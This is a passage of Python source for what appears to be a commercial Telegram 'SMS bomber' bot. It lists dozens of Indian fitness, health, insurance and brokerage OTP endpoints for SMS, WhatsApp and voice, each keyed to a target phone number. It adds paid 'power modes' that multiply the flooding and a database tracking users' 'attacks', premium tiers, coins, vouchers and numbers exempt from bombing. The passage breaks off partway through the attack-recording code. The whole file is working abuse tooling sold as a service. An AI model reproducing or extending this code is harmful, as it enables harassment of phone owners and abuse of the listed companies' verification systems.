    {'name': 'CultFit SMS', 'kind': 'sms', 'url': 'https://www.cult.fit/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'CultFit WhatsApp', 'kind': 'wa', 'url': 'https://www.cult.fit/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'CultFit Call', 'kind': 'call', 'url': 'https://www.cult.fit/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'FITTR SMS', 'kind': 'sms', 'url': 'https://api.fittr.com/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'FITTR WhatsApp', 'kind': 'wa', 'url': 'https://api.fittr.com/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'FITTR Call', 'kind': 'call', 'url': 'https://api.fittr.com/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Portea SMS', 'kind': 'sms', 'url': 'https://www.portea.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Portea WhatsApp', 'kind': 'wa', 'url': 'https://www.portea.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Portea Call', 'kind': 'call', 'url': 'https://www.portea.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Thyrocare SMS', 'kind': 'sms', 'url': 'https://www.thyrocare.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Thyrocare WhatsApp', 'kind': 'wa', 'url': 'https://www.thyrocare.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Thyrocare Call', 'kind': 'call', 'url': 'https://www.thyrocare.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'DrLalPathLabs SMS', 'kind': 'sms', 'url': 'https://www.lalpathlabs.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'DrLalPathLabs WhatsApp', 'kind': 'wa', 'url': 'https://www.lalpathlabs.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'DrLalPathLabs Call', 'kind': 'call', 'url': 'https://www.lalpathlabs.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'PolicyBazaar SMS', 'kind': 'sms', 'url': 'https://www.policybazaar.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'PolicyBazaar WhatsApp', 'kind': 'wa', 'url': 'https://www.policybazaar.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'PolicyBazaar Call', 'kind': 'call', 'url': 'https://www.policybazaar.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Acko SMS', 'kind': 'sms', 'url': 'https://www.acko.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Acko WhatsApp', 'kind': 'wa', 'url': 'https://www.acko.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Acko Call', 'kind': 'call', 'url': 'https://www.acko.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'GoDigit SMS', 'kind': 'sms', 'url': 'https://www.godigit.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'GoDigit WhatsApp', 'kind': 'wa', 'url': 'https://www.godigit.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'GoDigit Call', 'kind': 'call', 'url': 'https://www.godigit.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Coverfox SMS', 'kind': 'sms', 'url': 'https://www.coverfox.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Coverfox WhatsApp', 'kind': 'wa', 'url': 'https://www.coverfox.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Coverfox Call', 'kind': 'call', 'url': 'https://www.coverfox.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Turtlemint SMS', 'kind': 'sms', 'url': 'https://www.turtlemint.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Turtlemint WhatsApp', 'kind': 'wa', 'url': 'https://www.turtlemint.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Turtlemint Call', 'kind': 'call', 'url': 'https://www.turtlemint.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Groww SMS', 'kind': 'sms', 'url': 'https://groww.in/v1/api/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Groww WhatsApp', 'kind': 'wa', 'url': 'https://groww.in/v1/api/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Groww Call', 'kind': 'call', 'url': 'https://groww.in/v1/api/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Upstox SMS', 'kind': 'sms', 'url': 'https://api.upstox.com/v2/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Upstox WhatsApp', 'kind': 'wa', 'url': 'https://api.upstox.com/v2/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Upstox Call', 'kind': 'call', 'url': 'https://api.upstox.com/v2/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Dhan SMS', 'kind': 'sms', 'url': 'https://api.dhan.co/v2/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Dhan WhatsApp', 'kind': 'wa', 'url': 'https://api.dhan.co/v2/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Dhan Call', 'kind': 'call', 'url': 'https://api.dhan.co/v2/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}}
]



# ==========================================
# ⚡ POWER MODES
# ==========================================
POWER_MODES = {
    "100": {"label": "⚡ 100% Standard",        "mult": 1, "no_sleep": False, "vip_only": False, "owner_only": False},
    "200": {"label": "⚡⚡ 200% Boosted",       "mult": 2, "no_sleep": False, "vip_only": True,  "owner_only": False},
    "300": {"label": "⚡⚡⚡ 300% Overdrive",    "mult": 3, "no_sleep": False, "vip_only": True,  "owner_only": False},
    "max": {"label": "🔥 OWNER MAX (Continuous)", "mult": 3, "no_sleep": True,  "vip_only": True,  "owner_only": True},
}


def generate_voucher_code() -> str:
    return "".join(random.choices("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", k=10))


# ==========================================
# 💾 DATABASE MANAGER
# ==========================================
class Database:
    def __init__(self, db_path: str = DB_NAME):
        self.db_path = db_path
        self.conn = sqlite3.connect(db_path, check_same_thread=False)
        self.conn.row_factory = sqlite3.Row
        self.create_tables()

    def _commit_and_sync(self, reason: str, immediate: bool = False):
        self.conn.commit()
        sync_prefixes = (
            "grant_premium:", "revoke_premium:", "ban_status:",
            "protect_number:", "unprotect_number:", "add_channel:",
            "remove_channel:", "voucher_create:", "voucher_delete:",
            "voucher_redeem:", "coin_add:", "coin_deduct:", "daily_gift:",
            "setting:", "power_modes:",
        )
        if reason.startswith(sync_prefixes):
            hosting.mark_admin_change(reason)

    def create_tables(self):
        cursor = self.conn.cursor()

        cursor.execute("""
            CREATE TABLE IF NOT EXISTS users (
                user_id INTEGER PRIMARY KEY,
                username TEXT,
                first_name TEXT,
                premium_expiry DATETIME,
                is_banned INTEGER DEFAULT 0,
                referred_by INTEGER,
                referral_count INTEGER DEFAULT 0,
                total_attacks INTEGER DEFAULT 0,
                daily_attacks INTEGER DEFAULT 0,
                daily_attack_date TEXT,
                coins INTEGER DEFAULT 0,
                last_daily_gift TEXT,
                allowed_power_modes TEXT DEFAULT '100',
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS protected_numbers (
                phone TEXT PRIMARY KEY,
                added_by INTEGER,
                reason TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS force_channels (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                chat_id TEXT UNIQUE NOT NULL,
                title TEXT,
                invite_link TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS activity_logs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                action TEXT NOT NULL,
                details TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS vouchers (
                code TEXT PRIMARY KEY,
                coins INTEGER NOT NULL,
                uses_left INTEGER NOT NULL,
                expiry_date TEXT,
                created_by INTEGER,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS voucher_redemptions (
                voucher_code TEXT NOT NULL,
                user_id INTEGER NOT NULL,
                redeemed_at DATETIME DEFAULT CURRENT_TIMESTAMP,
                PRIMARY KEY (voucher_code, user_id)
            )
        """)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS settings (
                key TEXT PRIMARY KEY,
                value TEXT
            )
        """)

        self._ensure_columns()
        self.conn.commit()

    def _ensure_columns(self):
        cursor = self.conn.cursor()
        cursor.execute("PRAGMA table_info(users)")
        existing = {row["name"] for row in cursor.fetchall()}
        migrations = {
            "first_name": "TEXT",
            "is_banned": "INTEGER DEFAULT 0",
            "referred_by": "INTEGER",
            "referral_count": "INTEGER DEFAULT 0",
            "daily_attacks": "INTEGER DEFAULT 0",
            "daily_attack_date": "TEXT",
            "coins": "INTEGER DEFAULT 0",
            "last_daily_gift": "TEXT",
            "allowed_power_modes": "TEXT DEFAULT '100'",
        }
        for col, col_type in migrations.items():
            if col not in existing:
                cursor.execute(f"ALTER TABLE users ADD COLUMN {col} {col_type}")

    def get_setting(self, key: str, default=None):
        cursor = self.conn.cursor()
        cursor.execute("SELECT value FROM settings WHERE key = ?", (key,))
        row = cursor.fetchone()
        return row["value"] if row else default

    def set_setting(self, key: str, value):
        cursor = self.conn.cursor()
        cursor.execute(
            "INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)",
            (key, str(value)),
        )
        self._commit_and_sync(f"setting:{key}:{value}", immediate=True)

    def is_maintenance(self) -> bool:
        return self.get_setting("maintenance_mode", "0") == "1"

    def set_maintenance(self, enabled: bool):
        self.set_setting("maintenance_mode", "1" if enabled else "0")
        self.log_activity(ADMIN_ID, "MAINTENANCE", f"enabled={enabled}")

    def get_price(self, item_key: str) -> str:
        default = PURCHASE_CATALOG.get(item_key, {}).get("default_price", "N/A")
        return self.get_setting(f"price_{item_key}", default)

    def set_price(self, item_key: str, price: str):
        self.set_setting(f"price_{item_key}", price)
        self.log_activity(ADMIN_ID, "PRICE_UPDATED", f"{item_key} = {price}")

    def log_activity(self, user_id, action: str, details: str = "", immediate_sync: bool = False):
        cursor = self.conn.cursor()
        cursor.execute(
            "INSERT INTO activity_logs (user_id, action, details) VALUES (?, ?, ?)",
            (user_id, action, details),
        )
        self.conn.commit()
        if immediate_sync:
            hosting.mark_admin_change(f"log:{action}")

    def get_recent_logs(self, limit: int = 20):
        cursor = self.conn.cursor()
        cursor.execute("SELECT * FROM activity_logs ORDER BY id DESC LIMIT ?", (limit,))
        return cursor.fetchall()

    def add_user(self, user_id: int, username: str | None, first_name: str | None = "", referrer_id: int | None = None):
        cursor = self.conn.cursor()
        cursor.execute("SELECT user_id, referred_by FROM users WHERE user_id = ?", (user_id,))
        existing = cursor.fetchone()
        today_str = datetime.now().strftime("%Y-%m-%d")

        if existing is None:
            valid_referrer = None
            if referrer_id and referrer_id != user_id:
                cursor.execute("SELECT user_id FROM users WHERE user_id = ?", (referrer_id,))
                if cursor.fetchone():
                    valid_referrer = referrer_id

            cursor.execute(
                """
                INSERT INTO users (
                    user_id, username, first_name, referred_by, daily_attacks, daily_attack_date, coins, allowed_power_modes
                ) VALUES (?, ?, ?, ?, 0, ?, 0, '100')
                """,
                (user_id, username, first_name or "", valid_referrer, today_str),
            )
            self._commit_and_sync(f"new_user:{user_id}", immediate=False)
            self.log_activity(user_id, "NEW_USER", f"@{username or 'none'} ({first_name or ''})")

            if valid_referrer:
                return self._process_referral(valid_referrer, user_id)
        else:
            cursor.execute(
                "UPDATE users SET username = ?, first_name = ? WHERE user_id = ?",
                (username, first_name or "", user_id),
            )
            self.conn.commit()
        return None

    def _process_referral(self, referrer_id: int, referred_user_id: int):
        cursor = self.conn.cursor()
        cursor.execute("SELECT premium_expiry, referral_count FROM users WHERE user_id = ?", (referrer_id,))
        row = cursor.fetchone()
        if not row:
            return None

        now = datetime.now()
        current_expiry = self._parse_dt(row["premium_expiry"])
        base_time = current_expiry if (current_expiry and current_expiry > now) else now
        new_expiry = base_time + timedelta(hours=REFERRAL_REWARD_HOURS)
        new_ref_count = (row["referral_count"] or 0) + 1

        cursor.execute(
            "UPDATE users SET premium_expiry = ?, referral_count = ? WHERE user_id = ?",
            (new_expiry.isoformat(), new_ref_count, referrer_id),
        )
        self._commit_and_sync(f"referral:{referrer_id}", immediate=True)
        self.log_activity(
            referrer_id, "REFERRAL_REWARD",
            f"Referred user {referred_user_id} (+{REFERRAL_REWARD_HOURS}h premium)",
        )
        return {"referrer_id": referrer_id, "new_expiry": new_expiry, "referral_count": new_ref_count}

    def get_user(self, user_id: int):
        cursor = self.conn.cursor()
        cursor.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
        return cursor.fetchone()

    def get_all_user_ids(self):
        cursor = self.conn.cursor()
        cursor.execute("SELECT user_id FROM users WHERE is_banned = 0")
        return [row["user_id"] for row in cursor.fetchall()]

    def get_banned_users(self):
        cursor = self.conn.cursor()
        cursor.execute("SELECT user_id, username, first_name FROM users WHERE is_banned = 1 ORDER BY user_id")
        return cursor.fetchall()

    def get_premium_users(self):
        cursor = self.conn.cursor()
        now_iso = datetime.now().isoformat()
        cursor.execute(
            "SELECT user_id, username, first_name, premium_expiry FROM users "
            "WHERE premium_expiry IS NOT NULL AND premium_expiry > ? ORDER BY premium_expiry",
            (now_iso,),
        )
        return cursor.fetchall()

    def get_stats(self):
        cursor = self.conn.cursor()
        total_users = cursor.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        banned_users = cursor.execute("SELECT COUNT(*) FROM users WHERE is_banned = 1").fetchone()[0]
        total_attacks = cursor.execute("SELECT COALESCE(SUM(total_attacks), 0) FROM users").fetchone()[0]
        protected_count = cursor.execute("SELECT COUNT(*) FROM protected_numbers").fetchone()[0]
        channels_count = cursor.execute("SELECT COUNT(*) FROM force_channels").fetchone()[0]
        total_coins = cursor.execute("SELECT COALESCE(SUM(coins), 0) FROM users").fetchone()[0]
        voucher_count = cursor.execute("SELECT COUNT(*) FROM vouchers").fetchone()[0]

        now_iso = datetime.now().isoformat()
        active_premium = cursor.execute(
            "SELECT COUNT(*) FROM users WHERE premium_expiry IS NOT NULL AND premium_expiry > ?",
            (now_iso,),
        ).fetchone()[0]

        return {
            "total_users": total_users,
            "active_premium": active_premium,
            "banned_users": banned_users,
            "total_attacks": total_attacks,
            "protected_count": protected_count,
            "channels_count": channels_count,
            "total_coins": total_coins,
            "voucher_count": voucher_count,
        }

    @staticmethod
    def _parse_dt(val):
        if not val:
            return None
        if isinstance(val, datetime):
            return val
        try:
            return datetime.fromisoformat(str(val))
        except ValueError:
            return None

    def set_premium_days(self, user_id: int, days: int, extend: bool = False):
        cursor = self.conn.cursor()
        cursor.execute("SELECT premium_expiry FROM users WHERE user_id = ?", (user_id,))
        row = cursor.fetchone()
        if not row:
            cursor.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
            current_expiry = None
        else:
            current_expiry = self._parse_dt(row["premium_expiry"])

        now = datetime.now()
        if extend and current_expiry and current_expiry > now:
            expiry = current_expiry + timedelta(days=days)
        else:
            expiry = now + timedelta(days=days)

        cursor.execute("UPDATE users SET premium_expiry = ? WHERE user_id = ?", (expiry.isoformat(), user_id))
        self._commit_and_sync(f"grant_premium:{user_id}:{days}d", immediate=True)
        self.log_activity(user_id, "PREMIUM_GRANTED", f"{days} days -> {expiry.strftime('%Y-%m-%d %H:%M')}")
        return expiry

    def revoke_premium(self, user_id: int):
        cursor = self.conn.cursor()
        cursor.execute("UPDATE users SET premium_expiry = NULL WHERE user_id = ?", (user_id,))
        self._commit_and_sync(f"revoke_premium:{user_id}", immediate=True)
        self.log_activity(user_id, "PREMIUM_REVOKED", "Access removed by admin")

    def get_premium_expiry(self, user_id: int):
        row = self.get_user(user_id)
        if not row:
            return None
        exp = self._parse_dt(row["premium_expiry"])
        if exp and exp > datetime.now():
            return exp
        return None

    def is_premium(self, user_id: int) -> bool:
        return self.get_premium_expiry(user_id) is not None

    def set_ban_status(self, user_id: int, banned: bool):
        cursor = self.conn.cursor()
        cursor.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        cursor.execute("UPDATE users SET is_banned = ? WHERE user_id = ?", (1 if banned else 0, user_id))
        self._commit_and_sync(f"ban_status:{user_id}:{banned}", immediate=True)
        self.log_activity(user_id, "USER_BANNED" if banned else "USER_UNBANNED", f"status={banned}")

    def is_banned(self, user_id: int) -> bool:
        row = self.get_user(user_id)
        return bool(row and row["is_banned"] == 1)

    def get_allowed_power_modes(self, user_id: int) -> list:
        row = self.get_user(user_id)
        if not row:
            return ["100"]
        modes_raw = row["allowed_power_modes"] if "allowed_power_modes" in row.keys() else "100"
        if not modes_raw:
            return ["100"]
        modes = [m.strip() for m in str(modes_raw).split(",") if m.strip()]
        if "100" not in modes:
            modes.insert(0, "100")
        return modes

    def set_allowed_power_modes(self, user_id: int, modes: list):
        clean = [m for m in modes if m in POWER_MODES and m != "max"]
        if "100" not in clean:
            clean.insert(0, "100")
        cursor = self.conn.cursor()
        cursor.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        cursor.execute(
            "UPDATE users SET allowed_power_modes = ? WHERE user_id = ?",
            (",".join(clean), user_id),
        )
        self._commit_and_sync(f"power_modes:{user_id}:{','.join(clean)}", immediate=True)
        self.log_activity(user_id, "POWER_MODES_SET", ",".join(clean))

    def get_coins(self, user_id: int) -> int:
        row = self.get_user(user_id)
        if not row:
            return 0
        return int(row["coins"] or 0)

    def add_coins(self, user_id: int, amount: int, reason: str = "coin_add") -> int:
        cursor = self.conn.cursor()
        cursor.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        cursor.execute("UPDATE users SET coins = COALESCE(coins, 0) + ? WHERE user_id = ?", (amount, user_id))
        self._commit_and_sync(f"{reason}:{user_id}:{amount}", immediate=True)
        self.log_activity(user_id, "COINS_ADDED", f"+{amount} ({reason})")
        return self.get_coins(user_id)

    def deduct_coins(self, user_id: int, amount: int) -> bool:
        cursor = self.conn.cursor()
        cursor.execute("SELECT coins FROM users WHERE user_id = ?", (user_id,))
        row = cursor.fetchone()
        if not row or int(row["coins"] or 0) < amount:
            return False
        cursor.execute(
            "UPDATE users SET coins = coins - ? WHERE user_id = ? AND coins >= ?",
            (amount, user_id, amount),
        )
        if cursor.rowcount == 0:
            self.conn.rollback()
            return False
        self._commit_and_sync(f"coin_deduct:{user_id}:{amount}", immediate=True)
        self.log_activity(user_id, "COINS_DEDUCTED", f"-{amount}")
        return True

    def can_claim_daily_gift(self, user_id: int) -> bool:
        row = self.get_user(user_id)
        if not row:
            return True
        today = datetime.now().strftime("%Y-%m-%d")
        return row["last_daily_gift"] != today

    def claim_daily_gift(self, user_id: int, amount: int = DAILY_GIFT_COINS) -> int:
        cursor = self.conn.cursor()
        today = datetime.now().strftime("%Y-%m-%d")
        cursor.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        cursor.execute(
            "UPDATE users SET coins = COALESCE(coins, 0) + ?, last_daily_gift = ? WHERE user_id = ?",
            (amount, today, user_id),
        )
        self._commit_and_sync(f"daily_gift:{user_id}:{amount}", immediate=True)
        self.log_activity(user_id, "DAILY_GIFT_CLAIMED", f"+{amount} coins")
        return self.get_coins(user_id)

    def create_voucher(self, coins: int, uses: int, expiry_date, admin_id: int):
        cursor = self.conn.cursor()
        for _ in range(10):
            code = generate_voucher_code()
            try:
                cursor.execute(
                    "INSERT INTO vouchers (code, coins, uses_left, expiry_date, created_by) VALUES (?, ?, ?, ?, ?)",
                    (code, coins, uses, expiry_date, admin_id),
                )
                self._commit_and_sync(f"voucher_create:{code}:{coins}:{uses}", immediate=True)
                self.log_activity(admin_id, "VOUCHER_CREATED", f"code={code} coins={coins} uses={uses}")
                return code
            except sqlite3.IntegrityError:
                continue
        return None

    def get_voucher(self, code: str):
        code = code.strip().upper()
        cursor = self.conn.cursor()
        cursor.execute("SELECT * FROM vouchers WHERE code = ?", (code,))
        return cursor.fetchone()

    def redeem_voucher(self, code: str, user_id: int) -> dict:
        code = code.strip().upper()
        cursor = self.conn.cursor()

        cursor.execute("SELECT * FROM vouchers WHERE code = ?", (code,))
        v = cursor.fetchone()
        if not v:
            return {"error": "not_found"}

        if v["expiry_date"]:
            try:
                exp = datetime.fromisoformat(v["expiry_date"])
                if exp < datetime.now():
                    return {"error": "expired"}
            except ValueError:
                pass

        if int(v["uses_left"] or 0) <= 0:
            return {"error": "used_up"}

        cursor.execute(
            "SELECT 1 FROM voucher_redemptions WHERE voucher_code = ? AND user_id = ?",
            (code, user_id),
        )
        if cursor.fetchone():
            return {"error": "already_redeemed"}

        cursor.execute(
            "UPDATE vouchers SET uses_left = uses_left - 1 WHERE code = ? AND uses_left > 0",
            (code,),
        )
        if cursor.rowcount == 0:
            self.conn.rollback()
            return {"error": "used_up"}

        cursor.execute(
            "INSERT INTO voucher_redemptions (voucher_code, user_id) VALUES (?, ?)",
            (code, user_id),
        )
        cursor.execute(
            "UPDATE users SET coins = COALESCE(coins, 0) + ? WHERE user_id = ?",
            (v["coins"], user_id),
        )
        self._commit_and_sync(f"voucher_redeem:{code}:{user_id}:{v['coins']}", immediate=True)
        self.log_activity(user_id, "VOUCHER_REDEEMED", f"code={code} coins={v['coins']}")
        return {"success": True, "coins": int(v["coins"])}

    def delete_voucher(self, code: str) -> bool:
        code = code.strip().upper()
        cursor = self.conn.cursor()
        cursor.execute("DELETE FROM vouchers WHERE code = ?", (code,))
        deleted = cursor.rowcount > 0
        if deleted:
            self._commit_and_sync(f"voucher_delete:{code}", immediate=True)
            self.log_activity(ADMIN_ID, "VOUCHER_DELETED", f"code={code}")
        else:
            self.conn.commit()
        return deleted

    def list_vouchers(self):
        cursor = self.conn.cursor()
        cursor.execute("SELECT * FROM vouchers ORDER BY created_at DESC")
        return cursor.fetchall()

    def protect_number(self, phone: str, admin_id: int, reason: str = "Protected by Admin"):
        cursor = self.conn.cursor()
        cursor.execute(
            "INSERT OR REPLACE INTO protected_numbers (phone, added_by, reason) VALUES (?, ?, ?)",
            (phone, admin_id, reason),
        )
        self._commit_and_sync(f"protect_number:{phone}", immediate=True)
        self.log_activity(admin_id, "NUMBER_PROTECTED", f"+91 {phone} ({reason})")

    def unprotect_number(self, phone: str, admin_id: int):
        cursor = self.conn.cursor()
        cursor.execute("DELETE FROM protected_numbers WHERE phone = ?", (phone,))
        deleted = cursor.rowcount > 0
        if deleted:
            self._commit_and_sync(f"unprotect_number:{phone}", immediate=True)
            self.log_activity(admin_id, "NUMBER_UNPROTECTED", f"+91 {phone}")
        else:
            self.conn.commit()
        return deleted

    def is_number_protected(self, phone: str) -> bool:
        cursor = self.conn.cursor()
        cursor.execute("SELECT 1 FROM protected_numbers WHERE phone = ?", (phone,))
        return cursor.fetchone() is not None

    def get_protected_numbers(self):
        cursor = self.conn.cursor()
        cursor.execute("SELECT * FROM protected_numbers ORDER BY created_at DESC")
        return cursor.fetchall()

    def add_force_channel(self, chat_id: str, title: str = "", invite_link: str = ""):
        cursor = self.conn.cursor()
        cursor.execute(
            "INSERT OR REPLACE INTO force_channels (chat_id, title, invite_link) VALUES (?, ?, ?)",
            (str(chat_id).strip(), title.strip(), invite_link.strip()),
        )
        self._commit_and_sync(f"add_channel:{chat_id}", immediate=True)
        self.log_activity(ADMIN_ID, "FORCE_CHANNEL_ADD", f"{chat_id} ({title})")

    def remove_force_channel(self, chat_id: str):
        cursor = self.conn.cursor()
        cursor.execute("DELETE FROM force_channels WHERE chat_id = ?", (str(chat_id).strip(),))
        deleted = cursor.rowcount > 0
        if deleted:
            self._commit_and_sync(f"remove_channel:{chat_id}", immediate=True)
            self.log_activity(ADMIN_ID, "FORCE_CHANNEL_REMOVE", str(chat_id))
        else:
            self.conn.commit()
        return deleted

    def get_force_channels(self):
        cursor = self.conn.cursor()
        cursor.execute("SELECT * FROM force_channels ORDER BY id ASC")
        return cursor.fetchall()

    def record_attack_start(self, user_id: int, phone: str, duration: int, mode_label: str):
        today_str = datetime.now().strftime("%Y-%m-%d")
